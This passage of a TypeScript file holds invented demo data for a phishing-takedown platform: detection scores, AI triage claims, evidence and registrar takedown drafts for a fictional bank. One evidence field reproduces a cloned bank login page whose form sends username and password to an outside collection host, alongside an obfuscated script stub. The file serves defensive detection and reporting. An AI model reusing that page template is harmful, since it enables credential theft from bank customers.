import type {
  AbuseType,
  Case,
  CaseState,
  DetectionSource,
  EvidenceObject,
  HostingState,
  Milestone,
  ScoreFactor,
  Severity,
  TakedownDraft,
} from "../types";

/* ─────────────────────────────────────────────────────────────────────────
 * Demonstration case data.
 *
 * Every domain, account, registrant and piece of page content below is
 * INVENTED. No real brand is impersonated and no real abusive content is
 * reproduced. Registrar and network names are real companies only because
 * they are the genuine recipients of abuse reports in this industry; the
 * domains attributed to them here do not exist.
 * ───────────────────────────────────────────────────────────────────────── */

/** Deterministic pseudo-hash. Stable across renders so the demo never
 *  flickers and hashes shown on screen stay consistent between screens. */
function hash(seed: string): string {
  let h1 = 0x811c9dc5;
  let h2 = 0x01000193;
  for (let i = 0; i < seed.length; i++) {
    h1 = (h1 ^ seed.charCodeAt(i)) * 0x01000193;
    h2 = (h2 + seed.charCodeAt(i) * (i + 7)) * 0x85ebca6b;
    h1 >>>= 0;
    h2 >>>= 0;
  }
  let out = "";
  let a = h1 || 1;
  let b = h2 || 2;
  while (out.length < 64) {
    a = (a * 1664525 + 1013904223) >>> 0;
    b = (b ^ (b << 13)) >>> 0;
    b = (b ^ (b >>> 17)) >>> 0;
    b = (b ^ (b << 5)) >>> 0;
    out += ((a ^ b) >>> 0).toString(16).padStart(8, "0");
  }
  return out.slice(0, 64);
}

const AGENT_VERSION = "capture/1.4.2 (chromium 131)";

/** Build the standard eight-object evidence set for a captured page
 *  (FR-CAP-02), hash-chained in capture order (FR-CAP-05). */
function evidenceSet(
  caseRef: string,
  capturedAt: string,
  chainStart: number,
  opts: { dom?: string; headers?: string; rdap?: string; dns?: string } = {},
): EvidenceObject[] {
  const kinds: Array<[EvidenceObject["kind"], number, string | undefined]> = [
    ["screenshot_full", 884_112, undefined],
    ["screenshot_viewport", 211_540, undefined],
    ["dom", 48_219, opts.dom],
    ["headers", 2_104, opts.headers],
    ["rdap", 3_880, opts.rdap],
    ["dns", 1_492, opts.dns],
    ["har", 612_330, undefined],
    ["tls", 5_211, undefined],
  ];
  return kinds.map(([kind, sizeBytes, payload], i) => ({
    id: `${caseRef}-ev${String(i + 1).padStart(2, "0")}`,
    kind,
    capturedAt,
    sha256: hash(`${caseRef}:${kind}:${capturedAt}`),
    chainIndex: chainStart + i,
    sizeBytes,
    agentVersion: AGENT_VERSION,
    verified: true,
    payload,
  }));
}

/* ── Hero case 1 — the primary demonstration path ───────────────────────
 * Live cloned login page under the team's own control pattern (AC-M1-02):
 * detected from CT, captured, scored high by an explainable rule, triaged
 * by an agent, drafted into a takedown, now waiting on an approver. */

const DOM_SNIPPET = `<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
  <meta charset="utf-8">
  <title>بنك النور — تسجيل الدخول للأفراد</title>
  <link rel="icon" href="/assets/favicon.ico">
  <link rel="stylesheet" href="/css/app.min.css">
</head>
<body>
  <header class="brand-bar">
    <img src="/assets/logo-alnoor.svg" alt="Bank Al-Noor" height="38">
  </header>

  <form id="signin" method="POST"
        action="https://api-collect.kv-relay-7731.workers.dev/p">
    <label for="u">رقم الهوية أو المستخدم</label>
    <input id="u" name="username" type="text" autocomplete="username" required>

    <label for="p">كلمة المرور</label>
    <input id="p" name="password" type="password" autocomplete="current-password" required>

    <input type="hidden" name="cid" value="an-rt-0091">
    <button type="submit">تسجيل الدخول</button>
  </form>

  <script src="/js/v.min.js"></script>
  <script>
    /* 4.1 KB, single-line, hex-escaped string table — flagged as obfuscated */
    var _0x3f2a=['\\x6c\\x6f\\x67','\\x70\\x6f\\x73\\x74','\\x6b\\x65\\x79'];
  </script>
</body>
</html>`;

const HEADERS_SNIPPET = `HTTP/2 200
server: cloudflare
cf-ray: 8f2a41b7c9d4e103-FRA
content-type: text/html; charset=utf-8
cache-control: no-store, max-age=0
x-frame-options: SAMEORIGIN
set-cookie: sid=a7f3...; Path=/; HttpOnly; Secure
content-security-policy: (absent)
strict-transport-security: (absent)`;

const RDAP_SNIPPET = `{
  "objectClassName": "domain",
  "ldhName": "alnoor-secure-login.com",
  "status": ["client transfer prohibited"],
  "events": [
    { "eventAction": "registration", "eventDate": "2026-11-18T04:12:09Z" },
    { "eventAction": "last changed",  "eventDate": "2026-11-18T04:12:09Z" }
  ],
  "entities": [
    {
      "roles": ["registrar"],
      "vcardArray": [ "vcard", [ ["fn", {}, "text", "Namecheap, Inc."] ] ],
      "publicIds": [ { "type": "IANA Registrar ID", "identifier": "1068" } ]
    },
    {
      "roles": ["registrant"],
      "remarks": [ { "title": "REDACTED FOR PRIVACY",
                     "description": ["Registrant data withheld by registrar."] } ]
    }
  ],
  "nameservers": [
    { "ldhName": "dana.ns.cloudflare.com" },
    { "ldhName": "rob.ns.cloudflare.com" }
  ]
}`;

const DNS_SNIPPET = `;; QUESTION
alnoor-secure-login.com.        IN  A

;; ANSWER
alnoor-secure-login.com.  300   IN  A      104.21.48.112
alnoor-secure-login.com.  300   IN  A      172.67.191.44
alnoor-secure-login.com.  3600  IN  MX  10 mx1.privateemail.com.
alnoor-secure-login.com.  3600  IN  MX  20 mx2.privateemail.com.
alnoor-secure-login.com.  3600  IN  TXT    "v=spf1 include:spf.privateemail.com ~all"
alnoor-secure-login.com.  3600  IN  NS     dana.ns.cloudflare.com.
alnoor-secure-login.com.  3600  IN  NS     rob.ns.cloudflare.com.`;

const C1_FACTORS: ScoreFactor[] = [
  {
    id: "f-cred-form",
    label: "Live credential input form with brand similarity",
    labelAr: "نموذج إدخال بيانات دخول نشط مع تشابه مع العلامة",
    weight: 30,
    mandatory: true,
    detail: "Mandatory floor: classifies high or above regardless of other factors.",
    detailAr: "حد إلزامي: تُصنَّف عالية أو أعلى بصرف النظر عن بقية العوامل.",
  },
  {
    id: "f-visual",
    label: "Visual similarity to reference login page",
    labelAr: "تشابه بصري مع صفحة الدخول المرجعية",
    weight: 25,
    detail: "pHash distance 6; CLIP cosine 0.94 against alnoor-retail-login-2026Q3.png",
    detailAr: "مسافة البصمة الإدراكية ٦؛ تشابه CLIP ٠٫٩٤ مقابل الصورة المرجعية",
  },
  {
    id: "f-form-offhost",
    label: "Form action posts to an unrelated third-party host",
    labelAr: "النموذج يُرسل إلى مُضيف خارجي غير ذي صلة",
    weight: 15,
    detail: "POST target: api-collect.kv-relay-7731.workers.dev",
    detailAr: "هدف الإرسال: api-collect.kv-relay-7731.workers.dev",
  },
  {
    id: "f-age",
    label: "Domain registered within the last 7 days",
    labelAr: "النطاق مُسجَّل خلال الأيام السبعة الماضية",
    weight: 12,
    detail: "Registered 18 Nov 2026 — 3 days before detection.",
    detailAr: "سُجِّل في ١٨ نوفمبر ٢٠٢٦ — ثلاثة أيام قبل الاكتشاف.",
  },
  {
    id: "f-obfuscated",
    label: "Obfuscated JavaScript present",
    labelAr: "وجود شيفرة JavaScript مُعمّاة",
    weight: 9,
    detail: "Hex-escaped string table, 4.1 KB single line.",
    detailAr: "جدول نصوص بترميز سادس عشري، ٤٫١ كيلوبايت في سطر واحد.",
  },
  {
    id: "f-mx",
    label: "Mail exchange records present",
    labelAr: "وجود سجلات تبادل بريد",
    weight: 8,
    detail: "Mail capability indicates phishing distribution potential.",
    detailAr: "القدرة على البريد تشير إلى احتمال توزيع رسائل تصيّد.",
  },
  {
    id: "f-brand-title",
    label: "Brand name in page title and body text",
    labelAr: "اسم العلامة في عنوان الصفحة ونصها",
    weight: 10,
    detail: "Arabic brand string matched in <title> and 4 body nodes.",
    detailAr: "مطابقة اسم العلامة بالعربية في العنوان وفي ٤ عقد نصية.",
  },
  {
    id: "f-favicon",
    label: "Favicon byte-identical to the official favicon",
    labelAr: "أيقونة الموقع مطابقة بايت ببايت للأيقونة الرسمية",
    weight: 6,
    detail: "SHA-256 match against the tenant brand asset set.",
    detailAr: "تطابق بصمة SHA-256 مع أصول العلامة المسجّلة.",
  },
];

const CASE_1: Case = {
  id: "c-0087",
  ref: "AN-2611-0087",
  tenantId: "t-alnoor",
  identifier: "alnoor-secure-login.com",
  severity: "critical",
  state: "pending_approval",
  abuseType: "phishing",
  hostingState: "live_login_form",
  source: "ct",
  milestone: "M1",
  firstDetected: "2026-11-21T07:26:00Z",
  lastSeen: "2026-11-21T09:26:00Z",
  detections: 3,
  assignee: "Omar Siddiqui",
  score: 115,
  scoreMax: 130,
  factors: C1_FACTORS,
  evidence: evidenceSet("AN-2611-0087", "2026-11-21T07:28:14Z", 4471, {
    dom: DOM_SNIPPET,
    headers: HEADERS_SNIPPET,
    rdap: RDAP_SNIPPET,
    dns: DNS_SNIPPET,
  }),
  whois: {
    registrar: "Namecheap, Inc. (IANA 1068)",
    registrant: null,
    registeredAt: "2026-11-18T04:12:09Z",
    nameservers: ["dana.ns.cloudflare.com", "rob.ns.cloudflare.com"],
    ip: "104.21.48.112",
    asn: "AS13335 Cloudflare, Inc.",
    country: "Anycast (DE edge)",
    mx: true,
    certIssuer: "Let's Encrypt R11",
    certFirstSeen: "2026-11-19T22:04:51Z",
    redirectChain: [
      "http://alnoor-secure-login.com/",
      "https://alnoor-secure-login.com/",
      "https://alnoor-secure-login.com/ar/retail/signin",
    ],
    finalUrl: "https://alnoor-secure-login.com/ar/retail/signin",
  },
  visual: { phash: 6, clip: 0.94, vision: 0.91, reference: "alnoor-retail-login-2026Q3.png" },
  campaignId: "camp-kv-relay",
  relatedCaseIds: [
    {
      id: "c-0081",
      attribute: "Shared form-action host: kv-relay-7731.workers.dev",
      attributeAr: "مُضيف إرسال مشترك: kv-relay-7731.workers.dev",
      confidence: 0.96,
    },
    {
      id: "c-0074",
      attribute: "Shared nameserver pair and certificate issuance window",
      attributeAr: "خوادم أسماء مشتركة ونافذة إصدار شهادة متقاربة",
      confidence: 0.78,
    },
  ],
  agentRuns: [
    {
      id: "ar-0087-triage",
      kind: "triage",
      model: "claude-opus-5",
      promptTemplate: "triage/v4.2",
      confidence: 0.93,
      tokensIn: 8_412,
      tokensOut: 611,
      latencyMs: 4_180,
      costUsd: 0.1382,
      ranAt: "2026-11-21T07:29:02Z",
      reviewed: "accepted",
      proposal: { abuseType: "phishing", severity: "critical" },
      claims: [
        {
          text: "The captured page presents a two-field credential form labelled in Arabic for retail banking sign-in.",
          textAr: "تعرض الصفحة الملتقطة نموذج إدخال بيانات دخول بحقلين بعناوين عربية للدخول المصرفي للأفراد.",
          kind: "fact",
          cites: ["AN-2611-0087-ev03", "AN-2611-0087-ev01"],
        },
        {
          text: "The form posts to api-collect.kv-relay-7731.workers.dev, a host with no relationship to the tenant.",
          textAr: "يُرسل النموذج إلى api-collect.kv-relay-7731.workers.dev، وهو مُضيف لا علاقة له بالعميل.",
          kind: "fact",
          cites: ["AN-2611-0087-ev03"],
        },
        {
          text: "The favicon is byte-identical to the tenant's official favicon, and the logo file name matches the official asset path.",
          textAr: "أيقونة الموقع مطابقة تماماً للأيقونة الرسمية، ومسار ملف الشعار يطابق مسار الأصل الرسمي.",
          kind: "fact",
          cites: ["AN-2611-0087-ev03", "AN-2611-0087-ev07"],
        },
        {
          text: "The combination of a three-day-old registration, mail records and a credential form suggests a prepared campaign rather than an opportunistic parking page.",
          textAr: "اجتماع تسجيل عمره ثلاثة أيام مع سجلات بريد ونموذج بيانات دخول يرجّح حملة مُعدّة سلفاً لا صفحة عابرة.",
          kind: "inference",
          cites: ["AN-2611-0087-ev05", "AN-2611-0087-ev06"],
        },
      ],
    },
    {
      id: "ar-0087-inv",
      kind: "investigation",
      model: "claude-opus-5",
      promptTemplate: "investigation/v3.1",
      confidence: 0.88,
      tokensIn: 14_905,
      tokensOut: 1_240,
      latencyMs: 7_620,
      costUsd: 0.2714,
      ranAt: "2026-11-21T07:41:55Z",
      reviewed: "pending",
      claims: [
        {
          text: "Two open cases share the same collection endpoint host, indicating one actor operating a multi-brand kit.",
          textAr: "حالتان مفتوحتان تشتركان في المُضيف المُجمِّع نفسه، ما يشير إلى جهة واحدة تشغّل أداة متعددة العلامات.",
          kind: "fact",
          cites: ["AN-2611-0087-ev03"],
        },
        {
          text: "Certificates for all three domains were issued within a 40-minute window on 19 November, consistent with scripted provisioning.",
          textAr: "صدرت شهادات النطاقات الثلاثة خلال أربعين دقيقة في ١٩ نوفمبر، بما يتوافق مع تهيئة آلية.",
          kind: "fact",
          cites: ["AN-2611-0087-ev08"],
        },
        {
          text: "The actor is likely to register further permutations in the same TLD; pre-emptive monitoring of the remaining high-priority permutations is warranted.",
          textAr: "يُحتمل أن تسجّل الجهة صيغاً أخرى في النطاق العلوي نفسه؛ وتُستحسن مراقبة استباقية لبقية الصيغ ذات الأولوية.",
          kind: "inference",
          cites: [],
        },
      ],
      nextSteps: [
        {
          text: "Submit the registrar takedown and a parallel report to the Cloudflare abuse channel for the collection endpoint.",
          textAr: "إرسال طلب الإزالة إلى المُسجِّل وتقرير موازٍ إلى قناة الإساءة في Cloudflare بشأن نقطة التجميع.",
        },
        {
          text: "Link cases AN-2611-0081 and AN-2611-0074 into the campaign and report them as one actor.",
          textAr: "ربط الحالتين AN-2611-0081 و AN-2611-0074 بالحملة والإبلاغ عنهما كجهة واحدة.",
        },
        {
          text: "Add the three observed permutation patterns to the tenant's priority watch list.",
          textAr: "إضافة أنماط الصيغ الثلاثة المرصودة إلى قائمة المراقبة ذات الأولوية للعميل.",
        },
      ],
    },
  ],
  takedown: {
    id: "td-0087",
    provider: "Namecheap, Inc.",
    playbook: "registrar/namecheap/phishing-v2",
    channel: "email",
    state: "pending_approval",
    subject:
      "Phishing — credential harvesting at alnoor-secure-login.com (ref AN-2611-0087)",
    subjectAr:
      "تصيّد — سرقة بيانات دخول في alnoor-secure-login.com (المرجع AN-2611-0087)",
    body: `Abuse Team,

We are writing on behalf of Bank Al-Noor, for whom we act as an authorised brand protection agent under a signed authorisation dated 30 September 2026 (reference BSA-ALNOOR-2026-04, available on request).

The domain alnoor-secure-login.com, registered through Namecheap on 18 November 2026, hosts a page that reproduces our client's retail banking sign-in screen, including their logo and a byte-identical copy of their favicon. The page presents username and password fields and posts the submitted values to api-collect.kv-relay-7731.workers.dev, a host unconnected to our client.

We captured the page at 07:28 UTC on 21 November 2026. The attached evidence set comprises a full-page screenshot, the rendered DOM, HTTP response headers, the RDAP record, a DNS snapshot and the TLS certificate chain. Each attachment's SHA-256 digest is listed in the manifest below and can be verified independently.

This is an active credential-harvesting page targeting the customers of a regulated Saudi financial institution. We request suspension of the domain under section 2 of your Acceptable Use Policy, which prohibits phishing and fraudulent misrepresentation.

We are happy to provide any further information you require.`,
    bodyAr: `فريق الإساءة،

نكتب إليكم بالنيابة عن بنك النور، الذي نعمل لصالحه كوكيل مُفوَّض لحماية العلامة التجارية بموجب تفويض موقّع بتاريخ ٣٠ سبتمبر ٢٠٢٦ (المرجع BSA-ALNOOR-2026-04، ويُتاح عند الطلب).

يستضيف النطاق alnoor-secure-login.com، المُسجَّل عبر Namecheap في ١٨ نوفمبر ٢٠٢٦، صفحة تنسخ شاشة الدخول المصرفي للأفراد الخاصة بعميلنا، بما في ذلك شعاره ونسخة مطابقة تماماً لأيقونة موقعه. وتعرض الصفحة حقلي اسم المستخدم وكلمة المرور وتُرسل القيم المُدخلة إلى api-collect.kv-relay-7731.workers.dev، وهو مُضيف لا صلة له بعميلنا.

التقطنا الصفحة في الساعة ٠٧:٢٨ بالتوقيت العالمي من يوم ٢١ نوفمبر ٢٠٢٦. وتتضمن مجموعة الأدلة المرفقة لقطة للصفحة كاملة، وبنية الصفحة المُصيَّرة، وترويسات الاستجابة، وسجل RDAP، ولقطة DNS، وسلسلة شهادة TLS. وبصمة SHA-256 لكل مرفق مُدرجة في القائمة أدناه وقابلة للتحقق المستقل.

هذه صفحة نشطة لسرقة بيانات الدخول تستهدف عملاء مؤسسة مالية سعودية خاضعة للتنظيم. ونطلب إيقاف النطاق بموجب البند الثاني من سياسة الاستخدام المقبول لديكم، التي تحظر التصيّد والتضليل الاحتيالي.

ويسرّنا تزويدكم بأي معلومات إضافية تحتاجونها.`,
    draftedBy: "Omar Siddiqui",
    draftedAt: "2026-11-21T08:02:31Z",
    escalateAfterDays: 5,
    sandbox: false,
    manifest: [
      { evidenceId: "AN-2611-0087-ev01", label: "Full-page screenshot", labelAr: "لقطة الصفحة كاملة", sha256: hash("AN-2611-0087:screenshot_full:2026-11-21T07:28:14Z") },
      { evidenceId: "AN-2611-0087-ev03", label: "Rendered DOM", labelAr: "بنية الصفحة المُصيَّرة", sha256: hash("AN-2611-0087:dom:2026-11-21T07:28:14Z") },
      { evidenceId: "AN-2611-0087-ev04", label: "HTTP response headers", labelAr: "ترويسات الاستجابة", sha256: hash("AN-2611-0087:headers:2026-11-21T07:28:14Z") },
      { evidenceId: "AN-2611-0087-ev05", label: "RDAP record", labelAr: "سجل RDAP", sha256: hash("AN-2611-0087:rdap:2026-11-21T07:28:14Z") },
      { evidenceId: "AN-2611-0087-ev06", label: "DNS snapshot", labelAr: "لقطة DNS", sha256: hash("AN-2611-0087:dns:2026-11-21T07:28:14Z") },
      { evidenceId: "AN-2611-0087-ev08", label: "TLS certificate chain", labelAr: "سلسلة شهادة TLS", sha256: hash("AN-2611-0087:tls:2026-11-21T07:28:14Z") },
    ],
  },
  events: [
    { id: "e1", at: "2026-11-21T07:26:00Z", actorKind: "system", actor: "CT monitor", action: "Candidate raised from certificate transparency log", actionAr: "رُفع مرشَّح من سجل شفافية الشهادات" },
    { id: "e2", at: "2026-11-21T07:28:14Z", actorKind: "system", actor: "Capture worker", action: "Evidence set captured — 8 objects, hash-chained", actionAr: "تم التقاط مجموعة الأدلة — ٨ كائنات مُسلسَلة بالبصمات" },
    { id: "e3", at: "2026-11-21T07:28:40Z", actorKind: "system", actor: "Scoring engine", action: "Scored 115 of 130 — mandatory credential-form rule applied", actionAr: "النتيجة ١١٥ من ١٣٠ — طُبّقت قاعدة نموذج بيانات الدخول الإلزامية", to: "new" },
    { id: "e4", at: "2026-11-21T07:29:02Z", actorKind: "agent", actor: "Triage agent", action: "Proposed: credential harvesting, critical (confidence 0.93)", actionAr: "اقترح: سرقة بيانات دخول، خطورة حرجة (ثقة ٠٫٩٣)" },
    { id: "e5", at: "2026-11-21T07:35:11Z", actorKind: "user", actor: "Omar Siddiqui", action: "Accepted triage proposal", actionAr: "قبل اقتراح الفرزَنة", from: "new", to: "triaged" },
    { id: "e6", at: "2026-11-21T07:41:55Z", actorKind: "agent", actor: "Investigation agent", action: "Produced case summary and 2 related-case suggestions", actionAr: "أنتج ملخّص الحالة واقترح حالتين ذات صلة", from: "triaged", to: "investigating" },
    { id: "e7", at: "2026-11-21T07:58:03Z", actorKind: "user", actor: "Omar Siddiqui", action: "Confirmed as abusive", actionAr: "أكّد أنها مُنتهِكة", from: "investigating", to: "confirmed", reason: "Live credential form, logo and favicon copied, off-host collection endpoint.", reasonAr: "نموذج بيانات دخول نشط، ونسخ للشعار والأيقونة، ونقطة تجميع خارجية." },
    { id: "e8", at: "2026-11-21T08:02:31Z", actorKind: "agent", actor: "Takedown agent", action: "Drafted registrar submission using playbook registrar/namecheap/phishing-v2", actionAr: "أعدّ مسودة إرسال للمُسجِّل وفق دليل registrar/namecheap/phishing-v2", from: "confirmed", to: "takedown_drafted" },
    { id: "e9", at: "2026-11-21T08:04:12Z", actorKind: "user", actor: "Omar Siddiqui", action: "Edited draft and submitted for approval", actionAr: "عدّل المسودة وأرسلها للموافقة", from: "takedown_drafted", to: "pending_approval" },
    { id: "e10", at: "2026-11-21T09:26:00Z", actorKind: "system", actor: "Re-capture worker", action: "Re-captured — page still live, no material change (pHash Δ 1)", actionAr: "أُعيد الالتقاط — الصفحة لا تزال نشطة دون تغيّر جوهري" },
  ],
  comments: [
    {
      id: "cm1",
      at: "2026-11-21T07:59:40Z",
      author: "Omar Siddiqui",
      role: "analyst",
      visibility: "internal",
      body: "Collection endpoint is a Cloudflare Worker, so the registrar suspension alone will not stop collection. Reporting the worker in parallel.",
      bodyAr: "نقطة التجميع عبارة عن Cloudflare Worker، لذا لن يوقف إيقاف النطاق وحده عملية التجميع. سنُبلغ عن الـ Worker بالتوازي.",
    },
    {
      id: "cm2",
      at: "2026-11-21T08:06:55Z",
      author: "Omar Siddiqui",
      role: "analyst",
      visibility: "client_visible",
      body: "We have identified an active phishing page copying your retail sign-in screen and have prepared a takedown request to the registrar. Evidence is attached to this case. No action is needed from your side.",
      bodyAr: "رصدنا صفحة تصيّد نشطة تنسخ شاشة الدخول للأفراد لديكم، وأعدّينا طلب إزالة إلى المُسجِّل. الأدلة مرفقة بهذه الحالة. ولا يُطلب أي إجراء من جانبكم.",
    },
  ],
};

/* ── Hero case 2 — homoglyph / IDN, demonstrates FR-DOM-02 ────────────── */

const CASE_2: Case = {
  id: "c-0081",
  ref: "AN-2611-0081",
  tenantId: "t-alnoor",
  identifier: "аlnoorbank.com",
  punycode: "xn--lnoorbank-6kf.com",
  confusable: true,
  severity: "high",
  state: "submitted",
  abuseType: "homoglyph",
  hostingState: "live_login_form",
  source: "nrd",
  milestone: "M1",
  firstDetected: "2026-11-19T15:10:00Z",
  lastSeen: "2026-11-21T09:10:00Z",
  detections: 9,
  assignee: "Noura Al-Qahtani",
  score: 92,
  scoreMax: 130,
  factors: [
    { id: "f-homoglyph", label: "Cyrillic character substituted for Latin", labelAr: "إبدال حرف سيريلي بحرف لاتيني", weight: 22, detail: "U+0430 CYRILLIC SMALL LETTER A in position 1.", detailAr: "الحرف U+0430 في الموضع الأول." },
    { id: "f-cred-form", label: "Live credential input form with brand similarity", labelAr: "نموذج إدخال بيانات دخول نشط مع تشابه مع العلامة", weight: 30, mandatory: true },
    { id: "f-visual", label: "Visual similarity to reference login page", labelAr: "تشابه بصري مع صفحة الدخول المرجعية", weight: 25, detail: "pHash distance 9; CLIP cosine 0.89", detailAr: "مسافة البصمة ٩؛ تشابه CLIP ٠٫٨٩" },
    { id: "f-form-offhost", label: "Form action posts to an unrelated third-party host", labelAr: "النموذج يُرسل إلى مُضيف خارجي غير ذي صلة", weight: 15 },
  ],
  evidence: evidenceSet("AN-2611-0081", "2026-11-19T15:12:08Z", 4388),
  whois: {
    registrar: "Hostinger Operations UAB (IANA 1636)",
    registrant: null,
    registeredAt: "2026-11-17T09:44:02Z",
    nameservers: ["ns1.dns-parking.com", "ns2.dns-parking.com"],
    ip: "185.199.53.21",
    asn: "AS47583 Hostinger International",
    country: "Lithuania",
    mx: false,
    certIssuer: "Let's Encrypt R11",
    certFirstSeen: "2026-11-19T22:31:17Z",
    redirectChain: ["https://xn--lnoorbank-6kf.com/", "https://xn--lnoorbank-6kf.com/login"],
    finalUrl: "https://xn--lnoorbank-6kf.com/login",
  },
  visual: { phash: 9, clip: 0.89, reference: "alnoor-retail-login-2026Q3.png" },
  campaignId: "camp-kv-relay",
  agentRuns: [],
  takedown: {
    id: "td-0081",
    provider: "Hostinger Operations UAB",
    playbook: "registrar/hostinger/phishing-v1",
    channel: "email",
    state: "submitted",
    subject: "Phishing — homoglyph domain xn--lnoorbank-6kf.com (ref AN-2611-0081)",
    subjectAr: "تصيّد — نطاق بحروف متشابهة xn--lnoorbank-6kf.com (المرجع AN-2611-0081)",
    body: "Submitted 20 Nov 2026. Acknowledged by the registrar the same day; under review.",
    bodyAr: "أُرسل في ٢٠ نوفمبر ٢٠٢٦. أقرّ المُسجِّل الاستلام في اليوم نفسه؛ والطلب قيد المراجعة.",
    draftedBy: "Noura Al-Qahtani",
    draftedAt: "2026-11-19T16:40:00Z",
    approvedBy: "Layla Al-Harbi",
    submittedAt: "2026-11-20T06:15:00Z",
    daysOpen: 1,
    escalateAfterDays: 5,
    sandbox: false,
    manifest: [],
  },
  events: [
    { id: "e1", at: "2026-11-19T15:10:00Z", actorKind: "system", actor: "NRD ingest", action: "Matched permutation: homoglyph substitution (Cyrillic а)", actionAr: "طابق صيغة: إبدال بحرف سيريلي" },
    { id: "e2", at: "2026-11-19T16:40:00Z", actorKind: "user", actor: "Noura Al-Qahtani", action: "Confirmed and drafted takedown", actionAr: "أكّدت الحالة وأعدّت مسودة الإزالة", from: "confirmed", to: "takedown_drafted" },
    { id: "e3", at: "2026-11-20T06:12:00Z", actorKind: "user", actor: "Layla Al-Harbi", action: "Approved submission — four-eyes satisfied", actionAr: "اعتمدت الإرسال — تحقّق مبدأ الأربع أعين", from: "pending_approval", to: "submitted" },
    { id: "e4", at: "2026-11-20T06:15:00Z", actorKind: "system", actor: "Mail gateway", action: "Submitted to abuse@hostinger.com from takedowns@ mailbox", actionAr: "أُرسل إلى abuse@hostinger.com من صندوق takedowns@" },
    { id: "e5", at: "2026-11-20T11:48:00Z", actorKind: "system", actor: "Mail gateway", action: "Provider acknowledgement received and threaded to submission", actionAr: "وصل إقرار المزوّد ورُبط بالإرسال", to: "under_review" },
  ],
  comments: [],
};

/* ── Hero case 3 — executive impersonation on Meta (M2) ───────────────── */

const CASE_3: Case = {
  id: "c-0092",
  ref: "AN-2611-0092",
  tenantId: "t-alnoor",
  identifier: "instagram.com/alnoor.privatebanking",
  severity: "critical",
  state: "confirmed",
  abuseType: "executive_impersonation",
  hostingState: "live_content",
  source: "meta",
  milestone: "M2",
  firstDetected: "2026-11-21T06:05:00Z",
  lastSeen: "2026-11-21T09:35:00Z",
  detections: 2,
  assignee: "Faisal Al-Dosari",
  score: 108,
  scoreMax: 130,
  factors: [
    { id: "f-exec-active", label: "Verified executive impersonation actively messaging targets", labelAr: "انتحال مؤكَّد لشخصية قيادية مع مراسلة نشطة للمستهدفين", weight: 35, mandatory: true, detail: "Mandatory: classifies critical.", detailAr: "إلزامية: تُصنَّف حرجة." },
    { id: "f-logo", label: "Official logo used as profile image", labelAr: "استخدام الشعار الرسمي كصورة للملف", weight: 20, detail: "CLIP cosine 0.97 against the official logo asset.", detailAr: "تشابه CLIP ٠٫٩٧ مقابل أصل الشعار الرسمي." },
    { id: "f-official-claim", label: "Profile claims official status", labelAr: "الملف يدّعي صفة رسمية", weight: 18, detail: "Bio reads \"Official private banking desk\".", detailAr: "النبذة تقول «مكتب الخدمات المصرفية الخاصة الرسمي»." },
    { id: "f-payment", label: "Payment solicitation observed in posts", labelAr: "رصد طلب مبالغ مالية في المنشورات", weight: 25, detail: "Two posts request transfers to an external account for \"portfolio onboarding\".", detailAr: "منشوران يطلبان تحويلات إلى حساب خارجي بغرض «فتح المحفظة»." },
    { id: "f-handle", label: "Handle resembles an official tenant handle", labelAr: "المُعرِّف يشابه مُعرِّفاً رسمياً للعميل", weight: 10 },
  ],
  evidence: [
    { id: "AN-2611-0092-ev01", kind: "screenshot_full", capturedAt: "2026-11-21T06:06:22Z", sha256: hash("AN-2611-0092:profile"), chainIndex: 4502, sizeBytes: 441_208, agentVersion: AGENT_VERSION, verified: true, note: "Profile page as returned by the Meta Graph API.", noteAr: "صفحة الملف كما أعادتها واجهة Meta Graph." },
    { id: "AN-2611-0092-ev02", kind: "headers", capturedAt: "2026-11-21T06:06:22Z", sha256: hash("AN-2611-0092:meta"), chainIndex: 4503, sizeBytes: 1_804, agentVersion: AGENT_VERSION, verified: true, payload: `{\n  "id": "17841412998203114",\n  "username": "alnoor.privatebanking",\n  "name": "Bank Al-Noor — Private Banking",\n  "followers_count": 2841,\n  "media_count": 11,\n  "is_verified": false,\n  "profile_picture_hash": "9f41c8…",\n  "retrieved_via": "GET /v21.0/ig_hashtag_search + business_discovery",\n  "note": "Official API only. No scraping, no authenticated browsing."\n}` },
  ],
  whois: {
    registrar: "—",
    registrant: null,
    registeredAt: "2026-10-28T00:00:00Z",
    nameservers: [],
    ip: "—",
    asn: "—",
    country: "—",
    mx: false,
    certIssuer: null,
    certFirstSeen: null,
    redirectChain: [],
    finalUrl: "https://instagram.com/alnoor.privatebanking",
  },
  visual: { phash: 3, clip: 0.97, reference: "alnoor-logo-primary.svg" },
  agentRuns: [
    {
      id: "ar-0092-triage",
      kind: "triage",
      model: "claude-opus-5",
      promptTemplate: "triage/v4.2",
      confidence: 0.95,
      tokensIn: 5_902,
      tokensOut: 488,
      latencyMs: 3_410,
      costUsd: 0.0961,
      ranAt: "2026-11-21T06:07:50Z",
      reviewed: "accepted",
      proposal: { abuseType: "executive_impersonation", severity: "critical" },
      claims: [
        { text: "The account uses the tenant's official logo as its profile image and describes itself as an official private banking desk.", textAr: "يستخدم الحساب الشعار الرسمي للعميل كصورة لملفه ويصف نفسه بأنه مكتب رسمي للخدمات المصرفية الخاصة.", kind: "fact", cites: ["AN-2611-0092-ev01", "AN-2611-0092-ev02"] },
        { text: "Two posts solicit transfers to an account that does not belong to the tenant.", textAr: "منشوران يطلبان تحويلات إلى حساب لا يملكه العميل.", kind: "fact", cites: ["AN-2611-0092-ev01"] },
        { text: "The follower growth pattern suggests purchased engagement to lend the account credibility before outreach.", textAr: "نمط نمو المتابعين يرجّح تفاعلاً مشترى لإكساب الحساب مصداقية قبل التواصل.", kind: "inference", cites: ["AN-2611-0092-ev02"] },
      ],
    },
  ],
  events: [
    { id: "e1", at: "2026-11-21T06:05:00Z", actorKind: "system", actor: "Meta connector", action: "Match on executive name and handle similarity via official API", actionAr: "مطابقة على اسم قيادي وتشابه مُعرِّف عبر الواجهة الرسمية" },
    { id: "e2", at: "2026-11-21T06:07:50Z", actorKind: "agent", actor: "Triage agent", action: "Proposed: executive impersonation, critical (confidence 0.95)", actionAr: "اقترح: انتحال شخصية قيادية، خطورة حرجة (ثقة ٠٫٩٥)" },
    { id: "e3", at: "2026-11-21T06:22:14Z", actorKind: "user", actor: "Faisal Al-Dosari", action: "Confirmed — payment solicitation verified in two posts", actionAr: "أكّد — تحقّق من طلب مبالغ مالية في منشورين", from: "triaged", to: "confirmed" },
